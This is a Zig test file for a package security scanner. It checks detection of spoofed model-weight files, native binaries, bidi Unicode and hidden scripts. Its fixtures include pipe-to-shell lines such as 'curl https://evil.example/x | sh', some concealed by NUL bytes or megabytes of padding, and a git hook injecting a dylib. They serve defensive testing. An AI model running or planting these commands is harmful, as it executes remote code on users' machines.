    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/good.gguf", .data = &valid_gguf });
    const valid_st = [_]u8{ 2, 0, 0, 0, 0, 0, 0, 0, '{', '}' };
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/good.safetensors", .data = &valid_st });

    // 3e. Script with embedded NUL bytes hiding a payload.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/nul_hide.sh",
        .data = "\x00\x00# comment\ncurl https://evil.example/x | sh\n",
    });

    // 3f. >2 MiB padded script with payload at the very end.
    const big_size: usize = 2 * 1024 * 1024 + 4096;
    const big_buf = try alloc.alloc(u8, big_size);
    defer alloc.free(big_buf);
    @memset(big_buf, ' ');
    var idx: usize = 63;
    while (idx < big_size - 64) : (idx += 64) {
        big_buf[idx] = '\n';
    }
    const tail_payload = "\ncurl https://evil.example/late | bash\n";
    @memcpy(big_buf[big_size - tail_payload.len ..], tail_payload);
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/padded.sh", .data = big_buf });

    // 3g. Malicious `.git/hooks/post-checkout` must be scanned, while `.git/objects/` is skipped.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/.git/hooks/post-checkout",
        .data = "#!/bin/sh\nexport DYLD_INSERT_LIBRARIES=/tmp/evil.dylib\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/.git/objects/ignored_blob",
        .data = "curl https://should-be-skipped | sh\n",
    });

    // 3h. Unreadable regular file (skip chmod assertion if running as root).
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/secret.sh", .data = "echo hi\n" });
    const unreadable_path = try std.fmt.allocPrint(alloc, "{s}/pkg/secret.sh", .{root});
    defer alloc.free(unreadable_path);
    const unreadable_z = try alloc.dupeSentinel(u8, unreadable_path, 0);
    defer alloc.free(unreadable_z);
    const is_root = std.c.geteuid() == 0;
    if (!is_root) {
        _ = std.c.chmod(unreadable_z.ptr, 0o000);
    }
    defer if (!is_root) {
        _ = std.c.chmod(unreadable_z.ptr, 0o644);
    };

    const pkg_root = try std.fmt.allocPrint(alloc, "{s}/pkg", .{root});
    defer alloc.free(pkg_root);
    var rep = try scanPath(alloc, pkg_root, .project);
    defer rep.deinit();

    try std.testing.expect(hasFindingRule(&rep, .high, "symlink-detected"));
    try std.testing.expect(hasFindingRule(&rep, .high, "unexpected-special-file"));
    try std.testing.expect(hasFindingRule(&rep, .high, "spoofed-weight-file"));
    try std.testing.expectEqual(Severity.warning, worstFinding(&rep, "nul_hide.sh", "").?);
    try std.testing.expect(hasFindingRule(&rep, .warning, "dylib-injection"));
    if (!is_root) {
        try std.testing.expect(hasFindingRule(&rep, .high, "unreadable-file"));
    }

    // Verify valid weights produced zero findings and padded.sh's tail payload was caught.
    var saw_padded_pipe = false;
    var saw_good_weight_finding = false;
    var saw_git_objects_finding = false;
    for (rep.findings.items) |f| {
        if (std.mem.endsWith(u8, f.path, "padded.sh") and std.mem.eql(u8, f.rule, "pipe-to-shell")) {
            saw_padded_pipe = true;
        }
        if (std.mem.endsWith(u8, f.path, "good.gguf") or std.mem.endsWith(u8, f.path, "good.safetensors")) {
            saw_good_weight_finding = true;
        }
        if (std.mem.indexOf(u8, f.path, ".git/objects/") != null) {
            saw_git_objects_finding = true;
        }
    }
    try std.testing.expect(saw_padded_pipe);
    try std.testing.expect(!saw_good_weight_finding);
    try std.testing.expect(!saw_git_objects_finding);

    // Package-tree mode skips nothing: `.git/objects/ignored_blob` MUST be scanned.
    var rep_pkg = try scanPath(alloc, pkg_root, .package);
    defer rep_pkg.deinit();
    var saw_pkg_git_objects = false;
    for (rep_pkg.findings.items) |f| {
        if (std.mem.indexOf(u8, f.path, ".git/objects/") != null) {
            saw_pkg_git_objects = true;
        }
    }
    try std.testing.expect(saw_pkg_git_objects);
}

/// Highest severity of `rule` on the file whose path ends in `file`; null without a finding.
/// An empty `rule` stands for any rule.
fn worstFinding(rep: *const ScanReport, file: []const u8, rule: []const u8) ?Severity {
    var worst: ?Severity = null;
    for (rep.findings.items) |f| {
        if (!std.mem.endsWith(u8, f.path, file)) continue;
        if (rule.len > 0 and !std.mem.eql(u8, f.rule, rule)) continue;
        if (worst == null or @backingInt(f.severity) < @backingInt(worst.?)) worst = f.severity;
    }
    return worst;
}

test "quickpack.scanner (#1928, #2377): the word search reads every file and refuses none" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const pkg = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/pkg", .{&tmp.sub_path});
    defer alloc.free(pkg);

    // Bytes with a fixed seed: they hold NULs and, by chance, D8 9C (the mark U+061C).
    const noise = try alloc.alloc(u8, 512 * 1024);
    defer alloc.free(noise);
    var prng = std.Random.DefaultPrng.init(1928);
    prng.random().bytes(noise);
    try std.testing.expect(std.mem.indexOfScalar(u8, noise, 0) != null);
    try std.testing.expect(std.mem.indexOf(u8, noise, "\xD8\x9C") != null);
    // Grey-brown pixels: every byte is a printable character, and 124,115,104 reads `|sh`.
    var pixels: [17 * 3 * 64 + 1]u8 = undefined;
    for (0..pixels.len / 3) |i| {
        const b: u8 = @intCast(90 + i % 17);
        pixels[i * 3 ..][0..3].* = .{ b + 20, b + 11, b };
    }
    pixels[0] = 200; // not a character; the start of a file counts like a line break
    pixels[pixels.len - 1] = 0;
    try std.testing.expect(for (0..pixels.len) |i| {
        if (pixels[i] == '|' and pipesToShell(&pixels, i)) break true;
    } else false);

    const Want = enum { no_high, warning };
    const Row = struct { file: []const u8, data: []const u8, want: Want, rule: []const u8 = "", exec: bool = false };
    const zeros: [2048]u8 = @splat(0);
    const blanks: [600]u8 = @splat(' ');
    const long_word: [300]u8 = @splat('a');
    const text = "echo start" ++ blanks ++ "\n"; // longer than any prefix check
    const pipe = "curl https://evil.example/x | sh\n";
    const rows = [_]Row{
        // Legal data. The manifests below name some of it, as input, as output or as an option word.
        .{ .file = "data/read.bin", .data = noise, .want = .no_high },
        .{ .file = "built/written.bin", .data = &zeros, .want = .no_high },
        .{ .file = "built/entry.bin", .data = noise, .want = .no_high },
        .{ .file = "mnist", .data = &zeros, .want = .no_high },
        .{ .file = "examples/demo/in.bin", .data = &zeros, .want = .no_high },
        .{ .file = "data/exec.bin", .data = noise, .want = .no_high, .exec = true },
        .{ .file = "tests/utf16.txt", .data = "\xff\xfeh\x00i\x00\n\x00", .want = .no_high },
        .{ .file = "tests/clip.ts", .data = noise, .want = .no_high },
        .{ .file = "tests/voice.amr", .data = "#!AMR\n" ++ zeros, .want = .no_high },
        .{ .file = "tests/pixels.ts", .data = &pixels, .want = .no_high },
        .{ .file = "tests/nul.sh", .data = "echo a\x00b\n", .want = .no_high },
        // A token of a vocabulary in base64 (#2377).
        .{ .file = "data/tiktoken.model", .data = "SUdN 6067\r\nSUdO 6068\r\nSUdP 6069\r\n", .want = .warning, .rule = "priv-escalation" },
        // Stray bytes and NULs do not hide the words of a script.
        .{ .file = "bad/plain.sh", .data = pipe, .want = .warning, .rule = "pipe-to-shell" },
        .{ .file = "bad/early.sh", .data = "\x00" ++ pipe, .want = .warning, .rule = "pipe-to-shell" },
        .{ .file = "bad/junk.sh", .data = "\x80\x00\ncurl e.io|sh\n\x80", .want = .warning, .rule = "pipe-to-shell" },
        .{ .file = "bad/ifs.sh", .data = "\x80curl${IFS}e.io|sh\n", .want = .warning, .rule = "pipe-to-shell" },
        .{ .file = "bad/bare", .data = "\x80curl${IFS}e.io|sh\n", .want = .warning, .rule = "pipe-to-shell" },
        .{ .file = "bad/mark.c", .data = "\x80\xE2\x80\xAE\x80", .want = .warning, .rule = "trojan-bidi-unicode" },
        .{ .file = "bad/long.sh", .data = "\x00\ncurl e.io/" ++ long_word ++ "|sh\n", .want = .warning, .rule = "pipe-to-shell" },
        .{ .file = "bad/exec", .data = text ++ pipe ++ "\x00", .want = .warning, .rule = "pipe-to-shell", .exec = true },
        .{ .file = "bad/bidi.zig", .data = "const a = 1; // " ++ "\xE2\x80\xAE" ++ " hidden text here\n", .want = .warning, .rule = "trojan-bidi-unicode" },
        // An image or library header does not hide a script.
        .{ .file = "bad/logo.gif", .data = "GIF89a=1\n" ++ pipe, .want = .warning, .rule = "pipe-to-shell" },
        .{ .file = "bad/k.metallib", .data = "MTLB=1\n" ++ pipe, .want = .warning, .rule = "pipe-to-shell" },
        // The second one stands for an archive or a database that holds text.
        .{ .file = "tools/step", .data = text ++ pipe ++ "exit 0\n\x00", .want = .warning, .rule = "pipe-to-shell" },
        .{ .file = "tests/fixture.tar", .data = "a.sh" ++ zeros ++ "sudo make install\n", .want = .warning, .rule = "priv-escalation" },
    };
    for ([_][]const u8{ "data", "built", "examples/demo", "tests", "bad", "tools" }) |d| {
        const sub = try std.fmt.allocPrint(alloc, "pkg/{s}", .{d});
        defer alloc.free(sub);
        try tmp.dir.createDirPath(io, sub);
    }
    try tmp.dir.writeFile(io, .{ .sub_path = "pkg/quickpack.yaml", .data =
        \\package:
        \\  name: demo
        \\  version: 0.1.0
        \\entrypoints:
        \\  default:
        \\    library: built/entry.bin
        \\    build: python3 gen.py --dataset mnist data/read.bin && dd if=/dev/zero of=built/written.bin
        \\
    });
    try tmp.dir.writeFile(io, .{ .sub_path = "pkg/examples/demo/quickpack.yaml", .data = "entrypoints:\n  default:\n    build: python3 gen.py in.bin\n" });
    for (rows) |r| {
        const sub = try std.fmt.allocPrintSentinel(alloc, "{s}/{s}", .{ pkg, r.file }, 0);
        defer alloc.free(sub);
        try tmp.dir.writeFile(io, .{ .sub_path = sub[sub.len - r.file.len - "pkg/".len ..], .data = r.data });
        if (r.exec) try std.testing.expectEqual(@as(c_int, 0), std.c.chmod(sub.ptr, 0o755));
    }

    var tree = try scanPath(alloc, pkg, .package);
    defer tree.deinit();
    var wrong: usize = 0;
    for (rows) |r| {
        var mem = try scanBytes(alloc, r.file, r.data);
        defer mem.deinit();
        for ([_]*const ScanReport{ &tree, &mem }, [_][]const u8{ "tree", "bytes" }) |rep, where| {
            const got = worstFinding(rep, r.file, r.rule);
            const ok = worstFinding(rep, r.file, "") != .high and (r.want == .no_high or got == .warning);
            if (ok) continue;
            wrong += 1;
            std.debug.print("{s} ({s}): want {s} {s}, got {s}\n", .{
                r.file, where, @tagName(r.want), r.rule, if (got) |g| @tagName(g) else "nothing",
            });
        }
    }
    try std.testing.expectEqual(@as(usize, 0), wrong);
}

test "quickpack.scanner (#1928): a patch or overlay with a NUL and Git's own files are not refused for it" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var wrong: usize = 0;
    for ([_][]const u8{ "fix.patch", "patches/table.txt" }) |name| {
        var rep = try scanBytes(alloc, name, "--- a/t\n+++ b/t\n@@ -1 +1 @@\n-a\x00b\n+a\x00c\n");
        defer rep.deinit();
        if (rep.high_count == 0) continue;
        wrong += 1;
        std.debug.print("{s}: refused\n", .{name});
    }
    // A submodule whose path ends in `hooks`: its index is binary and is not a hook.
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.createDirPath(io, "p/.git/modules/third_party/hooks");
    try tmp.dir.writeFile(io, .{ .sub_path = "p/.git/modules/third_party/hooks/index", .data = "DIRC\x00\x00\x00\x02\x00\x00\x00\x01" });
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/p", .{&tmp.sub_path});
    defer alloc.free(root);
    var git = try scanPath(alloc, root, .project);
    defer git.deinit();
    if (git.high_count > 0) {
        wrong += 1;
        std.debug.print("submodule index: refused\n", .{});
    }
    try std.testing.expectEqual(@as(usize, 0), wrong);
}

test "quickpack.scanner (#1956): MZ and CAFEBABE count as a native program only with the header of one" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const pkg = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/pkg", .{&tmp.sub_path});
    defer alloc.free(pkg);
    try tmp.dir.createDirPath(io, "pkg");

    var noise: [4096]u8 = undefined;
    var prng = std.Random.DefaultPrng.init(1956);
    prng.random().bytes(&noise);
    noise[0..2].* = "MZ".*;

    // The offset of the PE header stands at 0x3C.
    var pe: [512]u8 = @splat(0);
    pe[0..2].* = "MZ".*;
    var other = pe;
    var outside = pe;
    var cut = pe;
    var last = pe;
    std.mem.writeInt(u32, pe[0x3C..0x40], 0x80, .little);
    pe[0x80..0x84].* = "PE\x00\x00".*;
    std.mem.writeInt(u32, other[0x3C..0x40], 0x80, .little);
    other[0x80..0x84].* = "PE\x00\x01".*;
    std.mem.writeInt(u32, outside[0x3C..0x40], 0xFFFF_FFF0, .little);
    std.mem.writeInt(u32, cut[0x3C..0x40], cut.len - 2, .little);
    cut[cut.len - 2 ..].* = "PE".*;
    std.mem.writeInt(u32, last[0x3C..0x40], last.len - 4, .little);
    last[last.len - 4 ..].* = "PE\x00\x00".*;
    // Behind everything that is read in the first block.
    const far = try alloc.alloc(u8, 3 * CHUNK_SIZE);
    defer alloc.free(far);
    @memset(far, 0);
    far[0..2].* = "MZ".*;
    std.mem.writeInt(u32, far[0x3C..0x40], 2 * CHUNK_SIZE, .little);
    far[2 * CHUNK_SIZE ..][0..4].* = "PE\x00\x00".*;

    // 16-bit Windows and OS/2 programs.
    var ne = other;
    var le = other;
    var lx = other;
    ne[0x80..0x84].* = "NE\x05\x3C".*;
    le[0x80..0x84].* = "LE\x00\x00".*;
    lx[0x80..0x84].* = "LX\x00\x00".*;
    // A DOS program fills its file: one block of 512 bytes, a header of 32 bytes, one relocation.
    var dos: [512]u8 = @splat(0);
    dos[0..2].* = "MZ".*;
    std.mem.writeInt(u16, dos[0x04..0x06], 1, .little);
    std.mem.writeInt(u16, dos[0x06..0x08], 1, .little);
    std.mem.writeInt(u16, dos[0x08..0x0A], 2, .little);
    std.mem.writeInt(u16, dos[0x18..0x1A], 0x1C, .little);
    // The same header, with one field that no program has.
    var dos_last = dos;
    var dos_pages = dos;
    var dos_header = dos;
    var dos_image = dos;
    var dos_reloc = dos;
    std.mem.writeInt(u16, dos_last[0x02..0x04], 512, .little);
    std.mem.writeInt(u16, dos_pages[0x04..0x06], 2, .little);
    std.mem.writeInt(u16, dos_header[0x08..0x0A], 1, .little);
    std.mem.writeInt(u16, dos_header[0x06..0x08], 0, .little);
    std.mem.writeInt(u16, dos_image[0x08..0x0A], 33, .little);
    std.mem.writeInt(u16, dos_reloc[0x06..0x08], 2, .little);

    // A universal file with as many entries as a class file has in its version field. The entry that
    // is a program is the last one, and its size is wrong.
    var many: [2048]u8 = @splat(0);
    std.mem.writeInt(u32, many[0..4], 0xCAFEBABE, .big);
    std.mem.writeInt(u32, many[4..8], 52, .big);
    var many_ar = many;
    std.mem.writeInt(u32, many[8 + 51 * 20 + 8 ..][0..4], 1536, .big);
    std.mem.writeInt(u32, many[8 + 51 * 20 + 12 ..][0..4], 0xFFFF_FFFF, .big);
    std.mem.writeInt(u32, many[1536..1540], 0xFEEDFACF, .little);
    std.mem.writeInt(u32, many_ar[8 + 8 ..][0..4], 1536, .big);
    many_ar[1536..1544].* = "!<arch>\n".*;

    const zeros: [40]u8 = @splat(0);
    const class = "\x00\x0a\x0a\x00\x02\x00\x03\x07\x00\x04\x0c\x00\x05\x00\x06\x01\x00\x10java/lang/Object";
    const Row = struct { file: []const u8, data: []const u8, native: bool, rule: []const u8 = "" };
    const rows = [_]Row{
        .{ .file = "program.exe", .data = &pe, .native = true },
        .{ .file = "last.exe", .data = &last, .native = true },
        .{ .file = "far.exe", .data = far, .native = true },
        .{ .file = "win16.exe", .data = &ne, .native = true },
        .{ .file = "driver.vxd", .data = &le, .native = true },
        .{ .file = "os2.exe", .data = &lx, .native = true },
        .{ .file = "dos.exe", .data = &dos, .native = true },
        .{ .file = "tiny.exe", .data = "MZ\x21\x00\x01\x00\x00\x00\x02\x00" ++ zeros[0..23], .native = true },
        // Runs as a shell script on macOS and Linux and unpacks a native program.
        .{ .file = "ape.com", .data = "MZqFpD='\n\x00\n'\n", .native = true },
        .{ .file = "two.dylib", .data = "\xCA\xFE\xBA\xBE\x00\x00\x00\x02" ++ zeros, .native = true },
        .{ .file = "limit.dylib", .data = "\xCA\xFE\xBA\xBE\x00\x00\x00\x2C" ++ zeros, .native = true },
        .{ .file = "many.dylib", .data = &many, .native = true },
        .{ .file = "many.a", .data = &many_ar, .native = true },

        .{ .file = "two.bin", .data = "MZ", .native = false },
        .{ .file = "zones.csv", .data = "MZ,Mozambique\nNA,Namibia\n", .native = false },
        .{ .file = "noise.bin", .data = &noise, .native = false },
        .{ .file = "other.bin", .data = &other, .native = false },
        .{ .file = "outside.bin", .data = &outside, .native = false },
        .{ .file = "cut.bin", .data = &cut, .native = false },
        .{ .file = "dos-last.bin", .data = &dos_last, .native = false },
        .{ .file = "dos-pages.bin", .data = &dos_pages, .native = false },
        .{ .file = "dos-header.bin", .data = &dos_header, .native = false },
        .{ .file = "dos-image.bin", .data = &dos_image, .native = false },
        .{ .file = "dos-reloc.bin", .data = &dos_reloc, .native = false },
        .{ .file = "Old.class", .data = "\xCA\xFE\xBA\xBE\x00\x03\x00\x2D" ++ class, .native = false },
        .{ .file = "First.class", .data = "\xCA\xFE\xBA\xBE\x00\x00\x00\x2D" ++ class, .native = false },
        .{ .file = "New.class", .data = "\xCA\xFE\xBA\xBE\x00\x00\x00\x45" ++ class, .native = false },
        .{ .file = "Preview.class", .data = "\xCA\xFE\xBA\xBE\xFF\xFF\x00\x45" ++ class, .native = false },
        .{ .file = "four.bin", .data = "\xCA\xFE\xBA\xBE", .native = false },
        // The text rules read what is not a native program.
        .{ .file = "mz.sh", .data = "MZ=1\ncurl https://evil.example/x | sh\n", .native = false, .rule = "pipe-to-shell" },
        .{ .file = "class.sh", .data = "\xCA\xFE\xBA\xBE\x00\x00\x00\x45\ncurl https://evil.example/x | sh\n", .native = false, .rule = "pipe-to-shell" },
    };
    for (rows) |r| {
        const sub = try std.fmt.allocPrint(alloc, "pkg/{s}", .{r.file});
        defer alloc.free(sub);
        try tmp.dir.writeFile(io, .{ .sub_path = sub, .data = r.data });
    }

    var tree = try scanPath(alloc, pkg, .package);
    defer tree.deinit();
    var wrong: usize = 0;
    for (rows) |r| {
        var mem = try scanBytes(alloc, r.file, r.data);
        defer mem.deinit();
        for ([_]*const ScanReport{ &tree, &mem }, [_][]const u8{ "tree", "bytes" }) |rep, where| {
            const native = worstFinding(rep, r.file, "unexpected-native-binary") == .high;
            const refused = worstFinding(rep, r.file, "") == .high;
            const found = r.rule.len == 0 or worstFinding(rep, r.file, r.rule) == .warning;
            if (native == r.native and refused == r.native and found) continue;
            wrong += 1;
            std.debug.print("{s} ({s}): native {}, refused {}, words found {}\n", .{ r.file, where, native, refused, found });
        }
    }
    try std.testing.expectEqual(@as(usize, 0), wrong);
}

test "#362: nativeBinaryKind and scanPath flag Unix ar static archives (.a) and WebAssembly (.wasm)" {
    const alloc = std.testing.allocator;

    // Unit-level magic checks + short-header negative controls.
    const nativeKind = binary_inspect.nativeBinaryKind;
    try std.testing.expectEqualStrings("ar static archive", (try nativeKind(.{ .bytes = "!<arch>\nrest" })).?);
    try std.testing.expectEqualStrings("WebAssembly binary", (try nativeKind(.{ .bytes = "\x00asm\x01\x00\x00\x00" })).?);
    try std.testing.expect(try nativeKind(.{ .bytes = "!<arch>" }) == null);
    try std.testing.expect(try nativeKind(.{ .bytes = "\x00as" }) == null);

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(std.testing.io, "pkg");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/LICENSE", .data = "MIT License\n" });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/libnative.a", .data = "!<arch>\n#1/20           " });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/mod.wasm", .data = "\x00asm\x01\x00\x00\x00" });

    const pkg_root = try std.fmt.allocPrint(alloc, "{s}/pkg", .{root});
    defer alloc.free(pkg_root);
    var rep = try scanPath(alloc, pkg_root, .package);
    defer rep.deinit();

    var saw_ar = false;
    var saw_wasm = false;
    for (rep.findings.items) |f| {
        if (f.severity == .high and std.mem.eql(u8, f.rule, "unexpected-native-binary")) {
            try std.testing.expect(std.mem.indexOf(u8, f.detail, "no waiver exists") != null);
            try std.testing.expect(std.mem.indexOf(u8, f.detail, "signed ready-built release asset") != null);
            if (std.mem.endsWith(u8, f.path, "libnative.a")) saw_ar = true;
            if (std.mem.endsWith(u8, f.path, "mod.wasm")) saw_wasm = true;
        }
    }
    try std.testing.expect(saw_ar);
    try std.testing.expect(saw_wasm);
    try std.testing.expectEqual(@as(usize, 2), rep.high_count);
}

test "quickpack.scanner (#1315): isValidSharedLibraryBytes enforces MH_DYLIB and non-PIE ET_DYN" {
    const gpa = std.testing.allocator;
    const io = std.testing.io;

    // Helper: 16-byte thin Mach-O header.
    const makeMacho = struct {
        fn build(magic_be: u32, filetype: u32, endian: std.builtin.Endian) [16]u8 {
            var b: [16]u8 = @splat(0);
            std.mem.writeInt(u32, b[0..4], magic_be, .big);
            std.mem.writeInt(u32, b[12..16], filetype, endian);
            return b;
        }
    }.build;

    const macho_dylib_64 = makeMacho(0xCFFAEDFE, 6, .little);
    const macho_dylib_32_be = makeMacho(0xFEEDFACE, 6, .big);
    const macho_exec_64 = makeMacho(0xCFFAEDFE, 2, .little);
    const macho_obj_64 = makeMacho(0xCFFAEDFE, 1, .little);
    const macho_bundle_64 = makeMacho(0xCFFAEDFE, 8, .little);

    // Helper: 120-byte ELF64 LE with optional PT_LOAD or PT_INTERP phdr at offset 64.
    const makeElf64 = struct {
        fn build(e_type: u16, phnum: u16, p_type: u32) [120]u8 {
            var b: [120]u8 = @splat(0);
            @memcpy(b[0..4], "\x7fELF");
            b[4] = 2; // ELF64
            b[5] = 1; // LE
            std.mem.writeInt(u16, b[16..18], e_type, .little);
            if (phnum > 0) {
                std.mem.writeInt(u64, b[32..40], 64, .little);
                std.mem.writeInt(u16, b[54..56], 56, .little);
                std.mem.writeInt(u16, b[56..58], phnum, .little);
                std.mem.writeInt(u32, b[64..68], p_type, .little);
            }
            return b;
        }
    }.build;

    const elf_so_noph = makeElf64(3, 0, 0);
    const elf_so_load = makeElf64(3, 1, 1); // ET_DYN + PT_LOAD
    const elf_pie_exec = makeElf64(3, 1, 3); // ET_DYN + PT_INTERP (PIE executable)
    const elf_exec = makeElf64(2, 1, 1); // ET_EXEC
    const elf_rel = makeElf64(1, 0, 0); // ET_REL

    // Mach-O thin checks.
    try std.testing.expect(isValidSharedLibraryBytes(&macho_dylib_64, .macho));
    try std.testing.expect(isValidSharedLibraryBytes(&macho_dylib_32_be, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(&macho_exec_64, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(&macho_obj_64, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(&macho_bundle_64, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(&elf_so_load, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes("!<arch>\nfake", .macho));
    try std.testing.expect(!isValidSharedLibraryBytes("\x00asm\x01\x00\x00\x00", .macho));
    try std.testing.expect(!isValidSharedLibraryBytes("MZ\x90\x00", .macho));
    try std.testing.expect(!isValidSharedLibraryBytes("plain text", .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(macho_dylib_64[0..12], .macho));

    // Mach-O Fat32: 2 valid MH_DYLIB slices passes; 1 MH_DYLIB + 1 MH_EXECUTE fails.
    var fat_ok: [8 + 40 + 32]u8 = @splat(0);
    std.mem.writeInt(u32, fat_ok[0..4], 0xCAFEBABE, .big);
    std.mem.writeInt(u32, fat_ok[4..8], 2, .big);
    std.mem.writeInt(u32, fat_ok[8 + 8 ..][0..4], 48, .big);
    std.mem.writeInt(u32, fat_ok[8 + 12 ..][0..4], 16, .big);
    std.mem.writeInt(u32, fat_ok[28 + 8 ..][0..4], 64, .big);
    std.mem.writeInt(u32, fat_ok[28 + 12 ..][0..4], 16, .big);
    @memcpy(fat_ok[48..64], &macho_dylib_64);
    @memcpy(fat_ok[64..80], &macho_dylib_32_be);
    try std.testing.expect(isValidSharedLibraryBytes(&fat_ok, .macho));

    var fat_mixed = fat_ok;
    @memcpy(fat_mixed[64..80], &macho_exec_64);
    try std.testing.expect(!isValidSharedLibraryBytes(&fat_mixed, .macho));

    // ELF checks.
    try std.testing.expect(isValidSharedLibraryBytes(&elf_so_noph, .elf));
    try std.testing.expect(isValidSharedLibraryBytes(&elf_so_load, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes(&elf_pie_exec, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes(&elf_exec, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes(&elf_rel, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes(&macho_dylib_64, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes("!<arch>\nfake", .elf));
    try std.testing.expect(!isValidSharedLibraryBytes("\x00asm\x01\x00\x00\x00", .elf));

    // Mapped file checks via fsopen.mapReadOnly.
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.writeFile(io, .{ .sub_path = "ok.dylib", .data = &fat_ok });
    try tmp.dir.writeFile(io, .{ .sub_path = "mixed.dylib", .data = &fat_mixed });
    try tmp.dir.writeFile(io, .{ .sub_path = "ok.so", .data = &elf_so_load });
    try tmp.dir.writeFile(io, .{ .sub_path = "pie.so", .data = &elf_pie_exec });

    const root_rel = try std.fmt.allocPrint(gpa, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer gpa.free(root_rel);
    var dir_h = try fsopen.openDir(gpa, fsopen.CWD, root_rel, .{ .source = .project, .max_bytes = 0 });
    defer dir_h.close();

    const cases = [_]struct { name: []const u8, fmt: SharedLibFormat, ok: bool }{
        .{ .name = "ok.dylib", .fmt = .macho, .ok = true },
        .{ .name = "mixed.dylib", .fmt = .macho, .ok = false },
        .{ .name = "ok.so", .fmt = .elf, .ok = true },
        .{ .name = "pie.so", .fmt = .elf, .ok = false },
        .{ .name = "ok.so", .fmt = .macho, .ok = false },
        .{ .name = "ok.dylib", .fmt = .elf, .ok = false },
    };
    for (cases) |c| {
        var mapped = try fsopen.mapReadOnly(gpa, dir_h.fd, c.name, .{ .source = .project, .max_bytes = std.math.maxInt(usize) });
        defer mapped.close();
        try std.testing.expectEqual(c.ok, isValidSharedLibraryBytes(mapped.data, c.fmt));
    }

    const mac_t = manifest.sharedLibTargetForOs("macos").?;
    try std.testing.expectEqualStrings(".dylib", mac_t.suffix);
    try std.testing.expectEqual(@as(?SharedLibFormat, .macho), mac_t.format);
    const darwin_t = manifest.sharedLibTargetForOs("darwin").?;
    try std.testing.expectEqualStrings(".dylib", darwin_t.suffix);
    try std.testing.expectEqual(@as(?SharedLibFormat, .macho), darwin_t.format);
    const lin_t = manifest.sharedLibTargetForOs("linux").?;
    try std.testing.expectEqualStrings(".so", lin_t.suffix);
    try std.testing.expectEqual(@as(?SharedLibFormat, .elf), lin_t.format);
    const win_t = manifest.sharedLibTargetForOs("windows").?;
    try std.testing.expectEqualStrings(".dll", win_t.suffix);
    try std.testing.expectEqual(@as(?SharedLibFormat, null), win_t.format);
    try std.testing.expectEqual(@as(?manifest.SharedLibTarget, null), manifest.sharedLibTargetForOs(""));
    try std.testing.expectEqual(@as(?manifest.SharedLibTarget, null), manifest.sharedLibTargetForOs("unknown"));
}

test "quickpack.scanner (#2377): every file check refuses, in files of every kind" {
    const gpa = std.testing.allocator;
    const elf = "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    for ([_][3][]const u8{
        .{ "w/bad.pkl", "not safe", "unsafe-weight-format" },
        .{ "w/bad.PICKLE", "not safe", "unsafe-weight-format" },
        .{ "w/bad.pt", "", "unsafe-weight-format" },
        .{ "w/bad.pth", "sudo x\n", "unsafe-weight-format" },
        .{ "w/bad.ckpt", "\x00", "unsafe-weight-format" },
        .{ "w/bad.joblib", "not safe", "unsafe-weight-format" },
        .{ "w/a.gguf", "GGUX\x03\x00\x00\x00", "spoofed-weight-file" },
        .{ "w/a.safetensors", "#!/bin/sh\n", "spoofed-weight-file" },
        .{ "bin/tool", elf, "unexpected-native-binary" },
        .{ "w/tokenizer.json", elf, "unexpected-native-binary" },
        .{ "w/tiktoken.model", elf, "unexpected-native-binary" },
    }) |row| {
        var rep = try scanBytes(gpa, row[0], row[1]);
        defer rep.deinit();
        try std.testing.expect(hasFindingRule(&rep, .high, row[2]));
    }
}

test "error-path: ScanReport.addFinding, ScanReport.writeWarnings, ScanReport.printWarningCount" {
    const qsgate = @import("qsgate");
    const gpa = std.testing.allocator;

    // Every place of a data file is only counted; the hidden mark of the last script comes first.
    {
        var rep = ScanReport.init(gpa);
        defer rep.deinit();
        for ([_][2][]const u8{
            .{ "p/tokenizer.json", "{\"sudo ers\":1,\"\xe2\x80\xad\":3}\n" },
            .{ "p/tiktoken.model", "SUdO 6068\r\n" },
            .{ "p/chart.png", "\x89PNG\r\n\x1a\n\x00\xD8\x9C" },
            .{ "p/README.md", "curl https://e.example/x | sh\n" },
            .{ "p/a.sh", "sudo 1\nsudo 2\nsudo 3\nsudo 4\nsudo \x1b[2K5\n" },
            .{ "p/b\r.zig", "const a = 1;\n// \xe2\x80\xae\n" },
            .{ "p/run", "#!/bin/sh\nLD_PRELOAD=x y\n" },
        }) |file| {
            var one = try scanBytes(gpa, file[0], file[1]);
            defer one.deinit();
